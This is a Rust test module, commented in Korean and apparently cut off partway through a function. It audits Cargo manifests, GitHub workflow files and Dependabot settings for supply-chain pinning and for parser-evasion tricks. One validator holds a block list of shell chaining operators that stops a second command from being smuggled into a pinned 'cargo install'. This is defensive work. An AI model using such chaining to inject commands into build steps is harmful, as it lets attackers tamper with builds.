//! 이슈 #29 공급망·워크플로·매니페스트 고정 INV-10 음성·양성 대조 시험 (`INV-03`, `INV-06`, `INV-08`, `INV-10`).

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::path::{Path, PathBuf};

const DEP_TABLES: [&str; 3] = ["dependencies", "dev-dependencies", "build-dependencies"];
const ALLOWED_WS_DEP_SUBKEYS: [&str; 4] = ["workspace", "features", "optional", "default-features"];
const FORBIDDEN_OVERRIDE_TABLES: [&str; 2] = ["patch", "replace"];

fn workspace_root() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(Path::parent)
        .expect("workspace root")
        .to_path_buf()
}

fn strip_yaml_comment(line: &str) -> &str {
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut prev_ws = true;
    for (i, ch) in line.char_indices() {
        if let Some(q) = quote {
            if esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
        } else if ch == '"' || ch == '\'' {
            quote = Some(ch);
            prev_ws = false;
            continue;
        } else if ch == '#' && prev_ws {
            return &line[..i];
        }
        prev_ws = ch.is_whitespace();
    }
    line
}

/// YAML 노드 선두의 `&anchor` 또는 `!tag` / `!!type` 속성을 제거한다.
fn strip_yaml_node_props(mut s: &str) -> &str {
    loop {
        s = s.trim_start();
        if let Some(rest) = s.strip_prefix('&') {
            let end = rest
                .find(|c: char| {
                    c.is_whitespace() || matches!(c, '{' | '[' | '"' | '\'' | ',' | '}')
                })
                .unwrap_or(rest.len());
            if end == 0 {
                break;
            }
            s = rest[end..].trim_start();
            continue;
        }
        if s.starts_with('!') && !s.starts_with("!=") {
            let rest = &s[1..];
            let end = if let Some(after_lt) = rest.strip_prefix('<') {
                after_lt.find('>').map_or(rest.len(), |idx| idx + 2)
            } else {
                rest.find(|c: char| {
                    c.is_whitespace() || matches!(c, '{' | '[' | '"' | '\'' | ',' | '}')
                })
                .unwrap_or(rest.len())
            };
            s = rest[end..].trim_start();
            continue;
        }
        break;
    }
    s
}

fn decode_quoted_hex_escape(chars: &[char], idx: &mut usize, digits: usize) -> Option<char> {
    let end = idx.checked_add(digits)?;
    if end > chars.len() {
        return None;
    }
    let mut val = 0u32;
    for &c in &chars[*idx..end] {
        let d = c.to_digit(16)?;
        val = val.checked_mul(16)?.checked_add(d)?;
    }
    let ch = char::from_u32(val)?;
    *idx = end;
    Some(ch)
}

/// 인용 문자열 안의 백슬래시 이스케이프를 실제 문자로 디코딩한다.
/// `\uXXXX`·`\UXXXXXXXX`(YAML 은 `\xXX` 포함)를 유니코드 스칼라로 풀어
/// `"\u0075ses"`·`"\x75ses"` 처럼 의미상 `uses`/`permissions`/`dependencies` 인 키가 정규화를 우회하지 못하게 한다.
fn decode_quoted_escapes(inner: &str, raw: &str, yaml: bool) -> Result<String, String> {
    let chars: Vec<char> = inner.chars().collect();
    let mut out = String::with_capacity(inner.len());
    let mut i = 0usize;
    while i < chars.len() {
        let ch = chars[i];
        if ch != '\\' {
            if !yaml && ch == '"' {
                return Err(format!("unexpected quote inside TOML key `{raw}`"));
            }
            out.push(ch);
            i += 1;
            continue;
        }
        i += 1;
        let Some(&esc) = chars.get(i) else {
            return Err(format!("dangling escape in quoted key `{raw}`"));
        };
        i += 1;
        let decoded = match esc {
            '0' if yaml => Some('\0'),
            'a' if yaml => Some('\u{0007}'),
            'b' => Some('\u{0008}'),
            't' => Some('\t'),
            'n' => Some('\n'),
            'v' if yaml => Some('\u{000b}'),
            'f' => Some('\u{000c}'),
            'r' => Some('\r'),
            'e' if yaml => Some('\u{001b}'),
            ' ' if yaml => Some(' '),
            '"' => Some('"'),
            '/' if yaml => Some('/'),
            '\\' => Some('\\'),
            'N' if yaml => Some('\u{0085}'),
            '_' if yaml => Some('\u{00a0}'),
            'L' if yaml => Some('\u{2028}'),
            'P' if yaml => Some('\u{2029}'),
            'x' if yaml => decode_quoted_hex_escape(&chars, &mut i, 2),
            'u' => decode_quoted_hex_escape(&chars, &mut i, 4),
            'U' => decode_quoted_hex_escape(&chars, &mut i, 8),
            _ => None,
        };
        match decoded {
            Some(c) => out.push(c),
            None if yaml => out.push(esc),
            None => {
                return Err(format!(
                    "unsupported escape `\\{esc}` in quoted key `{raw}`"
                ));
            }
        }
    }
    Ok(out)
}

fn unquote_yaml_scalar(raw: &str) -> String {
    let v = strip_yaml_node_props(raw.trim()).trim();
    if v.len() >= 2 && v.starts_with('"') && v.ends_with('"') {
        decode_quoted_escapes(&v[1..v.len() - 1], v, true).unwrap_or_else(|_| v.to_string())
    } else if v.len() >= 2 && v.starts_with('\'') && v.ends_with('\'') {
        v[1..v.len() - 1].replace("''", "'")
    } else {
        v.to_string()
    }
}

/// 인용 키(`"permissions":`, `'permissions':`)와 콜론 앞 공백(`permissions :`)을 정규화해 YAML `key: value` 를 분리한다.
fn split_yaml_kv(text: &str) -> Option<(String, String)> {
    let cleaned = strip_yaml_node_props(text.trim());
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut depth = 0i32;
    let mut prev_closed_quote = false;
    let bytes = cleaned.as_bytes();
    for (i, ch) in cleaned.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
                prev_closed_quote = true;
                continue;
            }
            prev_closed_quote = false;
            continue;
        }
        match ch {
            '"' | '\'' => {
                quote = Some(ch);
                prev_closed_quote = false;
            }
            '{' | '[' => {
                depth += 1;
                prev_closed_quote = false;
            }
            '}' | ']' => {
                depth -= 1;
                prev_closed_quote = false;
            }
            ':' if depth == 0 => {
                let next_ok = prev_closed_quote
                    || i + 1 == bytes.len()
                    || cleaned[i + 1..].starts_with(char::is_whitespace);
                if next_ok {
                    let raw_key = strip_yaml_node_props(cleaned[..i].trim()).trim();
                    if raw_key.is_empty() {
                        return None;
                    }
                    let key = if (raw_key.starts_with('"')
                        && raw_key.ends_with('"')
                        && raw_key.len() >= 2)
                        || (raw_key.starts_with('\'')
                            && raw_key.ends_with('\'')
                            && raw_key.len() >= 2)
                    {
                        unquote_yaml_scalar(raw_key)
                    } else if raw_key == "<<"
                        || raw_key.chars().all(|c| {
                            c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.' | '/')
                        })
                    {
                        raw_key.to_string()
                    } else {
                        return None;
                    };
                    let val = strip_yaml_node_props(cleaned[i + 1..].trim())
                        .trim()
                        .to_string();
                    return Some((key, val));
                }
                prev_closed_quote = false;
            }
            _ => {
                if !ch.is_whitespace() {
                    prev_closed_quote = false;
                }
            }
        }
    }
    None
}

fn split_flow_items(inner: &str) -> Vec<&str> {
    let mut items = Vec::new();
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut depth = 0i32;
    let mut start = 0usize;
    for (i, ch) in inner.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '{' | '[' => depth += 1,
            '}' | ']' => depth -= 1,
            ',' if depth == 0 => {
                let piece = inner[start..i].trim();
                if !piece.is_empty() {
                    items.push(piece);
                }
                start = i + 1;
            }
            _ => {}
        }
    }
    let tail = inner[start..].trim();
    if !tail.is_empty() {
        items.push(tail);
    }
    items
}

fn flow_braces_balanced(s: &str) -> bool {
    let st = s.trim();
    if !(st.starts_with('{') && st.ends_with('}')) {
        return false;
    }
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut depth = 0i32;
    for (idx, ch) in st.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '{' => depth += 1,
            '}' => {
                depth -= 1;
                if depth < 0 || (depth == 0 && idx + ch.len_utf8() != st.len()) {
                    return false;
                }
            }
            '[' | ']' => return false,
            _ => {}
        }
    }
    depth == 0 && quote.is_none()
}

fn collect_yaml_flow_kvs(
    flow: &str,
    name: &str,
    line_no: usize,
    out: &mut Vec<(String, String)>,
    errs: &mut Vec<String>,
) {
    let s = strip_yaml_node_props(flow.trim()).trim();
    if !flow_braces_balanced(s) {
        errs.push(format!(
            "{name}:{line_no}: multi-line or nested-sequence flow mapping is not allowed"
        ));
        return;
    }
    for item in split_flow_items(&s[1..s.len() - 1]) {
        let ic = strip_yaml_node_props(item);
        if ic.starts_with('*') {
            errs.push(format!(
                "{name}:{line_no}: YAML alias `{ic}` is not allowed"
            ));
            continue;
        }
        match split_yaml_kv(ic) {
            Some((k, v)) => {
                if k == "<<" {
                    errs.push(format!(
                        "{name}:{line_no}: YAML merge key `<<` is not allowed"
                    ));
                    continue;
                }
                if v.starts_with('*') {
                    errs.push(format!("{name}:{line_no}: YAML alias `{v}` is not allowed"));
                } else if v.starts_with('{') {
                    collect_yaml_flow_kvs(&v, name, line_no, out, errs);
                }
                out.push((k, v));
            }
            None => errs.push(format!(
                "{name}:{line_no}: malformed flow mapping entry `{item}`"
            )),
        }
    }
}

/// Detects YAML anchor (`&name`) or alias (`*name`) node indicators outside quoted scalars.
/// Wildcards inside quoted patterns (e.g. `"klaw-*"`) and non-node-start `*` (e.g.
/// `github/codeql-action/*`) are not flagged.
fn has_yaml_anchor_token(s: &str) -> bool {
    let chars: Vec<char> = s.chars().collect();
    let mut quote: Option<char> = None;
    let mut escaped = false;
    let mut i = 0usize;
    while i < chars.len() {
        let ch = chars[i];
        if let Some(q) = quote {
            if escaped {
                escaped = false;
            } else if q == '"' && ch == '\\' {
                escaped = true;
            } else if ch == q {
                if q == '\'' && chars.get(i + 1) == Some(&'\'') {
                    i += 1;
                } else {
                    quote = None;
                }
            }
            i += 1;
            continue;
        }
        if ch == '"' || ch == '\'' {
            let prev_non_ws = chars[..i].iter().rev().find(|c| !c.is_whitespace());
            let scalar_start = match prev_non_ws {
                None => true,
                Some(p) => matches!(p, ':' | '-' | '[' | '{' | ',' | '?'),
            };
            if scalar_start {
                quote = Some(ch);
            }
            i += 1;
            continue;
        }
        if ch == '&' || ch == '*' {
            let prev_ok = i == 0
                || chars[i - 1].is_whitespace()
                || matches!(chars[i - 1], ':' | '-' | '[' | '{' | ',');
            let next_ok = chars
                .get(i + 1)
                .is_some_and(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'));
            if prev_ok && next_ok {
                return true;
            }
        }
        i += 1;
    }
    false
}

fn has_unquoted_yaml_flow_brackets(s: &str) -> bool {
    let mut quote: Option<char> = None;
    let mut esc = false;
    for ch in s.chars() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '{' | '}' | '[' | ']' => return true,
            _ => {}
        }
    }
    false
}

/// TOML 한 줄에서 문자열 밖의 `#` 이후 주석을 잘라낸다(문자열 안 `#` 는 보존).
fn strip_toml_comment(line: &str) -> &str {
    let mut quote: Option<char> = None;
    let mut esc = false;
    for (i, ch) in line.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
        } else if ch == '"' || ch == '\'' {
            quote = Some(ch);
        } else if ch == '#' {
            return &line[..i];
        }
    }
    line
}

/// `=` 오른쪽 값이 짝 맞는 괄호(인라인 테이블·배열)와 따옴표로 닫혔는지 판별한다.
fn value_complete(value: &str) -> bool {
    let mut depth = 0i32;
    let mut quote: Option<char> = None;
    let mut esc = false;
    for ch in value.chars() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
        } else {
            match ch {
                '"' | '\'' => quote = Some(ch),
                '{' | '[' => depth += 1,
                '}' | ']' => depth -= 1,
                _ => {}
            }
        }
    }
    quote.is_none() && depth <= 0
}

fn unquote_toml_segment(raw: &str) -> Result<String, String> {
    let seg = raw.trim();
    if seg.is_empty() {
        return Err("empty TOML key segment".into());
    }
    if seg.starts_with("\"\"\"") || seg.starts_with("'''") {
        return Err(format!("multiline TOML key `{seg}` is not allowed"));
    }
    if seg.starts_with('"') {
        if seg.len() < 2 || !seg.ends_with('"') {
            return Err(format!("unterminated quoted TOML key `{seg}`"));
        }
        decode_quoted_escapes(&seg[1..seg.len() - 1], seg, false)
    } else if seg.starts_with('\'') {
        if seg.len() < 2 || !seg.ends_with('\'') || seg[1..seg.len() - 1].contains('\'') {
            return Err(format!("malformed literal TOML key `{seg}`"));
        }
        Ok(seg[1..seg.len() - 1].to_string())
    } else if seg
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
    {
        Ok(seg.to_string())
    } else {
        Err(format!("invalid bare TOML key segment `{seg}`"))
    }
}

/// 인용 세그먼트와 점 주변 공백(`["dependencies"."rayon"]`, `['dependencies' . rayon]`)을 정규화한다.
fn parse_toml_key_path(raw: &str) -> Result<Vec<String>, String> {
    let s = raw.trim();
    if s.is_empty() {
        return Err("empty TOML key path".into());
    }
    let mut parts = Vec::new();
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut start = 0usize;
    for (i, ch) in s.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '.' => {
                parts.push(unquote_toml_segment(&s[start..i])?);
                start = i + 1;
            }
            _ => {}
        }
    }
    if quote.is_some() {
        return Err(format!("unterminated quote in TOML key path `{s}`"));
    }
    parts.push(unquote_toml_segment(&s[start..])?);
    Ok(parts)
}

fn split_toml_kv(text: &str) -> Option<(&str, &str)> {
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut depth = 0i32;
    for (i, ch) in text.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '{' | '[' => depth += 1,
            '}' | ']' => depth -= 1,
            '=' if depth == 0 => {
                return Some((text[..i].trim(), text[i + 1..].trim()));
            }
            _ => {}
        }
    }
    None
}

fn parse_toml_inline_table(raw: &str) -> Result<Vec<(Vec<String>, String)>, String> {
    let s = raw.trim();
    if !(s.starts_with('{') && s.ends_with('}')) {
        return Err(format!("expected TOML inline table, got `{s}`"));
    }
    let mut quote: Option<char> = None;
    let mut esc = false;
    let mut depth = 0i32;
    for (idx, ch) in s.char_indices() {
        if let Some(q) = quote {
            if q == '"' && esc {
                esc = false;
            } else if q == '"' && ch == '\\' {
                esc = true;
            } else if ch == q {
                quote = None;
            }
            continue;
        }
        match ch {
            '"' | '\'' => quote = Some(ch),
            '{' => depth += 1,
            '}' => {
                depth -= 1;
                if depth < 0 || (depth == 0 && idx + ch.len_utf8() != s.len()) {
                    return Err(format!("unbalanced braces in inline table `{s}`"));
                }
            }
            _ => {}
        }
    }
    if depth != 0 || quote.is_some() {
        return Err(format!("unclosed inline table `{s}`"));
    }
    let mut out = Vec::new();
    let mut seen = BTreeSet::new();
    for item in split_flow_items(&s[1..s.len() - 1]) {
        let Some((k_raw, v_raw)) = split_toml_kv(item) else {
            return Err(format!("malformed inline table entry `{item}`"));
        };
        let k_path = parse_toml_key_path(k_raw)?;
        if !seen.insert(k_path.clone()) {
            return Err(format!("duplicate inline table key `{k_raw}`"));
        }
        out.push((k_path, v_raw.to_string()));
    }
    Ok(out)
}

#[derive(Debug)]
struct TomlHeader {
    path: Vec<String>,
    raw_name: String,
    line: usize,
}

#[derive(Debug)]
struct FlatTomlEntry {
    full_path: Vec<String>,
    raw_key: String,
    value: String,
    line: usize,
}

#[derive(Debug)]
struct ParsedTomlDoc {
    headers: Vec<TomlHeader>,
    entries: Vec<FlatTomlEntry>,
    parse_errors: Vec<String>,
}

fn expand_toml_entry(
    prefix: &[String],
    raw_key: &str,
    value: &str,
    line: usize,
    entries: &mut Vec<FlatTomlEntry>,
    parse_errors: &mut Vec<String>,
) {
    let trimmed = value.trim();
    if trimmed.starts_with('{') {
        match parse_toml_inline_table(trimmed) {
            Ok(sub_items) => {
                if sub_items.is_empty() {
                    entries.push(FlatTomlEntry {
                        full_path: prefix.to_vec(),
                        raw_key: raw_key.to_string(),
                        value: trimmed.to_string(),
                        line,
                    });
                } else {
                    for (sub_k, sub_v) in sub_items {
                        let mut next_path = prefix.to_vec();
                        next_path.extend(sub_k);
                        expand_toml_entry(&next_path, raw_key, &sub_v, line, entries, parse_errors);
                    }
                }
            }
            Err(e) => parse_errors.push(format!("line {line}: {e}")),
        }
    } else {
        entries.push(FlatTomlEntry {
            full_path: prefix.to_vec(),
            raw_key: raw_key.to_string(),
            value: trimmed.to_string(),
            line,
        });
    }
}

/// 주석을 제거한 TOML 을 정규화된 키 경로(`[table]` 세그먼트 인용 해제, 점 키·인라인 테이블 펼침)로 파싱한다.
fn parse_toml_doc(text: &str) -> ParsedTomlDoc {
    let mut headers = Vec::new();
    let mut entries = Vec::new();
    let mut parse_errors = Vec::new();
    if text.contains("\"\"\"") || text.contains("'''") {
        parse_errors
            .push("multiline TOML strings (`\"\"\"` / `'''`) are not allowed in Cargo.toml".into());
    }
    let mut current_table: Vec<String> = Vec::new();
    let mut pending: Option<(String, String, usize)> = None;

    for (idx, raw) in text.lines().enumerate() {
        let line_no = idx + 1;
        let clean = strip_toml_comment(raw).trim();
        if let Some((raw_key, mut value, start)) = pending.take() {
            if !clean.is_empty() {
                value.push(' ');
                value.push_str(clean);
            }
            if value_complete(&value) {
                match parse_toml_key_path(&raw_key) {
                    Ok(k_path) => {
                        let mut full = current_table.clone();
                        full.extend(k_path);
                        expand_toml_entry(
                            &full,
                            &raw_key,
                            &value,
                            start,
                            &mut entries,
                            &mut parse_errors,
                        );
                    }
                    Err(e) => parse_errors.push(format!("line {start}: {e}")),
                }
            } else {
                pending = Some((raw_key, value, start));
            }
            continue;
        }
        if clean.is_empty() {
            continue;
        }
        if clean.starts_with("[[") && clean.ends_with("]]") && clean.len() >= 4 {
            let inner = clean[2..clean.len() - 2].trim();
            match parse_toml_key_path(inner) {
                Ok(path) => {
                    current_table = path.clone();
                    headers.push(TomlHeader {
                        path,
                        raw_name: inner.to_string(),
                        line: line_no,
                    });
                }
                Err(e) => parse_errors.push(format!("line {line_no}: {e}")),
            }
            continue;
        }
        if clean.starts_with('[') && clean.ends_with(']') && clean.len() >= 2 {
            let inner = clean[1..clean.len() - 1].trim();
            match parse_toml_key_path(inner) {
                Ok(path) => {
                    current_table = path.clone();
                    headers.push(TomlHeader {
                        path,
                        raw_name: inner.to_string(),
                        line: line_no,
                    });
                }
                Err(e) => parse_errors.push(format!("line {line_no}: {e}")),
            }
            continue;
        }
        if let Some((k_raw, v_raw)) = split_toml_kv(clean) {
            let raw_key = k_raw.to_string();
            let value = v_raw.to_string();
            if value_complete(&value) {
                match parse_toml_key_path(&raw_key) {
                    Ok(k_path) => {
                        let mut full = current_table.clone();
                        full.extend(k_path);
                        expand_toml_entry(
                            &full,
                            &raw_key,
                            &value,
                            line_no,
                            &mut entries,
                            &mut parse_errors,
                        );
                    }
                    Err(e) => parse_errors.push(format!("line {line_no}: {e}")),
                }
            } else {
                pending = Some((raw_key, value, line_no));
            }
        } else {
            parse_errors.push(format!(
                "line {line_no}: unexpected TOML statement `{clean}`"
            ));
        }
    }
    if let Some((raw_key, _, start)) = pending {
        parse_errors.push(format!(
            "line {start}: unclosed multiline value for `{raw_key}`"
        ));
    }
    ParsedTomlDoc {
        headers,
        entries,
        parse_errors,
    }
}

fn unquote_toml_string(value: &str) -> Option<String> {
    let v = value.trim();
    if v.len() >= 2
        && ((v.starts_with('"') && v.ends_with('"')) || (v.starts_with('\'') && v.ends_with('\'')))
    {
        unquote_toml_segment(v).ok()
    } else {
        None
    }
}

fn doc_has_header(doc: &ParsedTomlDoc, want: &[&str]) -> bool {
    doc.headers
        .iter()
        .any(|h| h.path.len() == want.len() && h.path.iter().zip(want).all(|(a, b)| a == b))
}

fn doc_values<'a>(doc: &'a ParsedTomlDoc, full_path: &[&str]) -> Vec<&'a str> {
    doc.entries
        .iter()
        .filter(|e| {
            e.full_path.len() == full_path.len()
                && e.full_path.iter().zip(full_path).all(|(a, b)| a == b)
        })
        .map(|e| e.value.as_str())
        .collect()
}

/// `uses:` 줄에서 `action@<ref>` 의 `<ref>` 부분만 바꾼다. 현재 SHA 를 하드코딩하지 않고
/// 실제 줄에서 읽으므로 Dependabot 이 SHA 를 범프해도 대조 변이가 no-op 이 되지 않는다.
fn retag_action(workflow: &str, action: &str, new_ref: &str) -> Option<String> {
    let needle = format!("{action}@");
    let at = workflow.find(&needle)?;
    let line_start = workflow[..at].rfind('\n').map_or(0, |i| i + 1);
    if !workflow[line_start..at].contains("uses") {
        return None;
    }
    let start = at + needle.len();
    let rest = &workflow[start..];
    let end = rest.find(|c: char| c.is_whitespace()).unwrap_or(rest.len());
    let mut out = String::with_capacity(workflow.len());
    out.push_str(&workflow[..start]);
    out.push_str(new_ref);
    out.push_str(&rest[end..]);
    Some(out)
}

fn is_lower_hex_40(s: &str) -> bool {
    s.len() == 40
        && s.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
        && !s.bytes().all(|b| b == b'0')
}

fn act_is_rust_cache(target: &str) -> bool {
    let lower = target.trim().to_ascii_lowercase();
    lower == "swatinem/rust-cache"
        || lower.starts_with("swatinem/rust-cache@")
        || lower.starts_with("swatinem/rust-cache/")
}

/// flow mapping 안에 `key`(대소문자 무시) 토큰이 하나라도 있으면 true.
fn flow_contains_key_ci(flow: &str) -> bool {
    let s = flow.trim();
    if !flow_braces_balanced(s) {
        return true;
    }
    for item in split_flow_items(&s[1..s.len() - 1]) {
        let Some((k, v)) = split_yaml_kv(item) else {
            return true;
        };
        if k.eq_ignore_ascii_case("key") {
            return true;
        }
        let vt = v.trim();
        if vt.starts_with('{') && flow_contains_key_ci(vt) {
            return true;
        }
    }
    false
}

#[derive(Debug, Default)]
struct PendingStep {
    dash_indent: usize,
    job: Option<String>,
    rust_cache_uses_line: Option<usize>,
    saw_with: bool,
    in_with: bool,
    with_indent: usize,
    with_child_indent: Option<usize>,
    key_values: Vec<(usize, String)>,
    malformed: bool,
}

#[derive(Debug, Default)]
struct RustCacheKeyObservation {
    uses_line: usize,
    job: Option<String>,
    keys: Vec<(usize, String)>,
    malformed: bool,
}

fn finalize_step(pending: &mut Option<PendingStep>, obs: &mut Vec<RustCacheKeyObservation>) {
    let Some(ps) = pending.take() else {
        return;
    };
    if let Some(uses_line) = ps.rust_cache_uses_line {
        obs.push(RustCacheKeyObservation {
            uses_line,
            job: ps.job.clone(),
            keys: ps.key_values.clone(),
            malformed: ps.malformed,
        });
    }
}

/// `cargo install ... klaw-gov` 설치는 `--locked --git https://github.com/klaw-lean4/klaw-spec --rev <40-hex>` 로
/// 고정되어야 하며, 검증된 `--rev` 를 캡처해 rust-cache key prefix 대조에 사용한다.
fn audit_klaw_gov_install(
    name: &str,
    line_no: usize,
    command: &str,
    job: Option<&str>,
    klaw_gov_rev: &mut Option<String>,
    saw_install: &mut bool,
    errs: &mut Vec<String>,
) {
    let words: Vec<&str> = command.split_whitespace().collect();
    let is_cargo_install = words.first() == Some(&"cargo") && words.get(1) == Some(&"install");
    // A9b: `&&`/`;`/`|` 등으로 이어 붙인 두 번째 설치가 첫 번째 핀 뒤에 숨지 못하게
    // 셸 연산자와 중복 `--rev`/`cargo` 토큰을 fail-closed 로 거부한다.
    let has_shell_operator = ["&", ";", "|", "`", "$(", ">", "<", "\n"]
        .iter()
        .any(|op| command.contains(op));
    let rev_token_count = words
        .iter()
        .filter(|w| **w == "--rev" || w.starts_with("--rev="))
        .count();
    let cargo_token_count = words.iter().filter(|w| **w == "cargo").count();
    if !is_cargo_install
        || !words.contains(&"klaw-gov")
        || has_shell_operator
        || rev_token_count > 1
        || cargo_token_count > 1
    {
        errs.push(format!(
            "{name}:{line_no}: `cargo install ... klaw-gov` must run as a standalone simple command"
        ));
        return;
    }
    // A10: ci.yml 설치 단계는 governance job 안에 있어야 한다. check 등 다른 job 으로
    // 옮기면 governance 러너에는 klaw-gov 가 없으므로 설치로 세지 않고 오류로 남긴다.
    if name == "ci.yml" && job != Some("governance") {
        errs.push(format!(
            "{name}:{line_no}: `cargo install ... klaw-gov` must run in the `governance` job (found in job `{}`)",
            job.unwrap_or("<unknown>")
        ));
        return;
    }
    let has_locked = words.contains(&"--locked");
    let has_mutable_ref = words.iter().any(|w| {
        matches!(*w, "--tag" | "--branch") || w.starts_with("--tag=") || w.starts_with("--branch=")
    });
    let git_ok = words.windows(2).any(|pair| {
        pair[0] == "--git"
            && matches!(
                pair[1],
                "https://github.com/klaw-lean4/klaw-spec"
                    | "https://github.com/klaw-lean4/klaw-spec.git"
            )
    });
    let rev = words
        .windows(2)
        .find(|pair| pair[0] == "--rev" && is_lower_hex_40(pair[1]))
        .map(|pair| pair[1]);
    let Some(rev) = rev else {
        errs.push(format!(
            "{name}:{line_no}: `cargo install ... klaw-gov` must pin `--locked --git https://github.com/klaw-lean4/klaw-spec --rev <40-hex>` without `--tag`/`--branch`"
        ));
        return;
    };
    if !has_locked || has_mutable_ref || !git_ok {
        errs.push(format!(
            "{name}:{line_no}: `cargo install ... klaw-gov` must pin `--locked --git https://github.com/klaw-lean4/klaw-spec --rev <40-hex>` without `--tag`/`--branch`"
        ));
        return;
    }
    // A9c (NEW_Q3): 허용된 플래그·단일 crate 외 인자(`--root`/`--path`·추가 crate 등)를 차단한다.
    let mut idx = 2;
    let mut saw_git_flag = false;
    let mut disallowed_arg: Option<&str> = None;
    while idx < words.len() {
        match words[idx] {
            "--locked" | "--force" | "klaw-gov" => idx += 1,
            "--git" if !saw_git_flag => {
                saw_git_flag = true;
                idx += 2;
            }
            "--rev" => idx += 2,
            other => {
                disallowed_arg = Some(other);
                break;
            }
        }
    }
    if let Some(arg) = disallowed_arg {
        errs.push(format!(
            "{name}:{line_no}: `cargo install ... klaw-gov` has disallowed argument `{arg}`"
        ));
        return;
    }
    *saw_install = true;
    match klaw_gov_rev.as_deref() {
        Some(prev) if prev != rev => errs.push(format!(
            "{name}:{line_no}: conflicting `klaw-gov` `--rev` pins (`{prev}` vs `{rev}`)"
        )),
        Some(_) => {}
        None => *klaw_gov_rev = Some(rev.to_string()),
    }
}

/// block scalar(`run: |` / `run: >`) 안의 논리 명령 하나를 검사한다. 단일 행 `run:` 과
/// 같은 게이트(`cargo` + `install` + `klaw-gov`)를 적용해, `klaw-gov` 설치가 아닌
/// block-scalar 줄을 과탐하지 않게 한다(P7).
fn audit_block_scalar_command(
    name: &str,
    line_no: usize,
    command: &str,
    job: Option<&str>,
    klaw_gov_rev: &mut Option<String>,
    saw_install: &mut bool,
    errs: &mut Vec<String>,
) {
    if command.contains("cargo") && command.contains("install") && command.contains("klaw-gov") {
        audit_klaw_gov_install(name, line_no, command, job, klaw_gov_rev, saw_install, errs);
    }
}

// klaw-spec#45 allowlist extension (parity with klaw-gov supply-chain-check).
const DEPENDABOT_ALLOWED_DAYS: &[&str] = &[
    "monday",
    "tuesday",
    "wednesday",
    "thursday",
    "friday",
    "saturday",
    "sunday",
];
const DEPENDABOT_ALLOWED_UPDATE_TYPES: &[&str] = &["minor", "patch"];
const DEPENDABOT_ALLOWED_IGNORE_DEPENDENCIES: &[&str] = &["klaw-*", "ksem-*"];
const DEPENDABOT_ALLOWED_TIMEZONES: &[&str] = &["Asia/Seoul"];

fn is_valid_schedule_time(s: &str) -> bool {
    let b = s.as_bytes();
    if b.len() != 5 || b[2] != b':' {
        return false;
    }
    if !b[..2].iter().all(u8::is_ascii_digit) || !b[3..].iter().all(u8::is_ascii_digit) {
        return false;
    }
    let hh = u32::from(b[0] - b'0') * 10 + u32::from(b[1] - b'0');
    let mm = u32::from(b[3] - b'0') * 10 + u32::from(b[4] - b'0');
    hh <= 23 && mm <= 59
}

#[derive(Default, Debug)]
struct DepUpdateEntry {
    ecosystem: Option<String>,
    directory: Option<String>,
    target_branch: Option<String>,
    schedule_interval: Option<String>,
    schedule_day: Option<String>,
    schedule_time: Option<String>,
    schedule_timezone: Option<String>,
    open_pr_limit: Option<String>,
    commit_prefix: Option<String>,
    groups: BTreeMap<String, Vec<String>>,
    group_update_types: BTreeMap<String, Vec<String>>,
    group_update_types_declared: BTreeSet<String>,
    group_update_types_item_groups: BTreeSet<String>,
    ignore_dependencies: Vec<String>,
    ignore_item_lines: usize,
    seen_keys: BTreeSet<String>,
    seen_group_subkeys: BTreeMap<String, BTreeSet<String>>,
}

#[derive(Clone, Debug)]
enum DepSubCtx {
    None,
    Schedule(usize),
    CommitMessage(usize),
    Groups {
        base_indent: usize,
        group_indent: Option<usize>,
        current_group: Option<String>,
        patterns_indent: Option<usize>,
        update_types_indent: Option<usize>,
    },
    Ignore {
        base_indent: usize,
    },
}

/// 주석을 제거한 `.github/dependabot.yml` 을 들여쓰기 기반 블록 YAML 로 파싱해 생태계·그룹·디렉터리·일정을 검증한다.
fn audit_dependabot(dep_text: &str, errs: &mut Vec<String>) {
    let mut tokens: Vec<(usize, String, usize)> = Vec::new();
    for (idx, raw) in dep_text.lines().enumerate() {
        let line_no = idx + 1;
        if raw.contains('\t') {
            errs.push(format!(
                "dependabot.yml:{line_no}: tab indentation is forbidden"
            ));
            return;
        }
